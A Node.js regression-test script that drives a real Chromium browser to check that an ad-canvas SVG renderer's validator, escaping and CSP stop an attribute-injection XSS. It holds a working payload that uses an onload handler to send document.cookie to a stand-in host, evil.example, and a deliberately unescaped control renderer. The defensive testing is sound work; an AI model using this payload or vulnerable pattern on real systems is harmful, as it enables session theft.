// THE XSS, IN A REAL BROWSER.
//
//   node --import tsx scripts/drive-xss.mjs
//
// The ad canvas renders an SVG that is injected into the dashboard with
// `dangerouslySetInnerHTML` and also served as `image/svg+xml` from our own
// origin. A posted layer `weight` of `700" onload="fetch('…'+document.cookie)`
// closed the attribute the renderer was building and opened an event handler —
// proven by rendering it, not by reading the code.
//
// Code review cannot settle whether a browser executes a string. So this points
// a real Chromium at four cases and watches for one thing: a request leaving for
// the attacker's host, which is what the payload does when it runs.
//
//   1. the payload through the validator, injected with innerHTML  (dashboard)
//   2. the payload with the validator SKIPPED, injected the same way (escaping
//      on its own, which is the second guard)
//   3. the payload served as image/svg+xml with our headers        (direct hit)
//   4. THE CONTROL — the same payload with NEITHER guard, which MUST fire, or
//      this script proves nothing at all.
//
// Exit 0 only when 1–3 are silent AND 4 fires.

import { createRequire } from "node:module";
import { createServer } from "node:http";

const { docFromUntrusted, renderSvg, SVG_RESPONSE_HEADERS } = await import("../src/backend/ad-canvas.ts");

let chromium = null;
try { chromium = createRequire("/opt/node-tools/")("playwright").chromium; }
catch { try { chromium = createRequire(import.meta.url)("playwright").chromium; } catch { /* none */ } }
if (!chromium) {
  console.error("No Playwright available — this driver needs a real browser and will not pretend otherwise.");
  process.exit(2);
}

const EXFIL = "https://evil.example/stolen";
const PAYLOAD = `700" onload="fetch('${EXFIL}?c='+document.cookie)`;

const rawDoc = {
  id: "x", brandId: "brand-a", placementId: "feed-square", background: "#101828",
  origin: { kind: "blank" },
  layers: [{
    kind: "text", id: "a", role: "headline", x: 0.1, y: 0.2, w: 0.8, anchor: "top-left",
    text: "Half price this week", sizeEm: 0.09, colour: "#ffffff",
    weight: PAYLOAD, align: "left", lineHeight: 1.15,
  }],
};

const validated = renderSvg(docFromUntrusted(rawDoc, "brand-a"));   // both guards
const escapedOnly = renderSvg(rawDoc);                               // guard 2 only
// NEITHER GUARD: the pre-fix renderer, reconstructed by putting the payload
// straight into the attribute. This is the control.
const unguarded = `<svg xmlns="http://www.w3.org/2000/svg" width="400" height="200" viewBox="0 0 400 200">`
  + `<text x="20" y="100" fill="#fff" font-size="24" font-weight="${PAYLOAD}">Half price this week</text></svg>`;

const page = (svg) => `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>canvas</title></head>`
  + `<body><div id="host"></div><script>document.getElementById("host").innerHTML = ${JSON.stringify(svg)};</script></body></html>`;

const server = createServer((req, res) => {
  const send = (body, headers) => { res.writeHead(200, headers); res.end(body); };
  if (req.url === "/validated") return send(page(validated), { "content-type": "text/html; charset=utf-8" });
  if (req.url === "/escaped") return send(page(escapedOnly), { "content-type": "text/html; charset=utf-8" });
  if (req.url === "/unguarded") return send(page(unguarded), { "content-type": "text/html; charset=utf-8" });
  if (req.url === "/direct.svg") return send(validated, SVG_RESPONSE_HEADERS);
  if (req.url === "/direct-unguarded.svg") return send(unguarded, SVG_RESPONSE_HEADERS);
  res.writeHead(404); res.end();
});
await new Promise((r) => server.listen(0, "127.0.0.1", r));
const origin = `http://127.0.0.1:${server.address().port}`;

const browser = await chromium.launch({ args: ["--no-sandbox"] });
const results = [];

async function visit(path, label) {
  const ctx = await browser.newContext();
  // The attacker's host is intercepted rather than reached: a hit here is the
  // payload executing, and nothing leaves this machine either way.
  let hits = 0;
  await ctx.route("**/evil.example/**", async (route) => { hits++; await route.fulfill({ status: 204, body: "" }); });
  const p = await ctx.newPage();
  const consoleErrors = [];
  p.on("console", (m) => { if (m.type() === "error") consoleErrors.push(m.text()); });
  await p.goto(`${origin}${path}`, { waitUntil: "load" });
  // The handler fires on load; give the fetch a moment to be attempted.
  await p.waitForTimeout(700);
  // And ask the DOM directly, which catches a handler that was attached but
  // whose request was blocked for some other reason.
  const attrs = await p.evaluate(() => {
    const out = [];
    for (const el of document.querySelectorAll("*")) {
      for (const a of el.getAttributeNames()) if (/^on/i.test(a)) out.push(`${el.tagName}@${a}`);
    }
    return out;
  }).catch(() => []);
  await ctx.close();
  results.push({ label, path, hits, handlers: attrs, consoleErrors });
  return { hits, attrs };
}

await visit("/validated", "1. validated + escaped, innerHTML");
await visit("/escaped", "2. escaping only, innerHTML");
await visit("/direct.svg", "3. served as image/svg+xml with our headers");
await visit("/unguarded", "CONTROL: neither guard, innerHTML");
await visit("/direct-unguarded.svg", "CONTROL: neither guard, served as image/svg+xml");

await browser.close();
server.close();

let failed = false;
for (const r of results) {
  const control = r.label.startsWith("CONTROL");
  const fired = r.hits > 0 || r.handlers.length > 0;
  const verdict = control
    ? (fired ? "FIRED (as it must)" : "DID NOT FIRE — the control is broken, so nothing here is evidence")
    : (fired ? "EXECUTED" : "silent");
  if (control ? !fired : fired) failed = true;
  console.log(`${verdict.padEnd(42)} ${r.label}`);
  if (r.handlers.length) console.log(`    handlers present in the DOM: ${r.handlers.join(", ")}`);
  if (r.hits) console.log(`    requests to the attacker's host: ${r.hits}`);
}

// The direct-SVG control is allowed to be blocked by the CSP: that is the third
// guard doing its job, not a broken control — it is reported, not enforced.
const svgControl = results.find((r) => r.path === "/direct-unguarded.svg");
if (svgControl && svgControl.hits === 0 && svgControl.handlers.length === 0) {
  console.log("\nNote: the unguarded SVG served WITH our headers also stayed silent — that is the");
  console.log("response CSP (default-src 'none'; sandbox) holding on its own, behind the other two.");
  failed = results.some((r) => !r.label.startsWith("CONTROL") && (r.hits > 0 || r.handlers.length > 0))
    || !results.find((r) => r.path === "/unguarded")?.hits;
}

// The tally `verify:drivers` reads. Five configurations, each a behaviour.
const proven = results.filter((r) => (r.label.startsWith("CONTROL") ? (r.hits > 0 || r.handlers.length > 0) : (r.hits === 0 && r.handlers.length === 0))).length;
console.log(`\n${proven} proven, ${results.length - proven} broken`);
console.log(failed ? "FAILED" : "PASSED — the payload runs only with every guard removed.");
process.exit(failed ? 1 : 0);
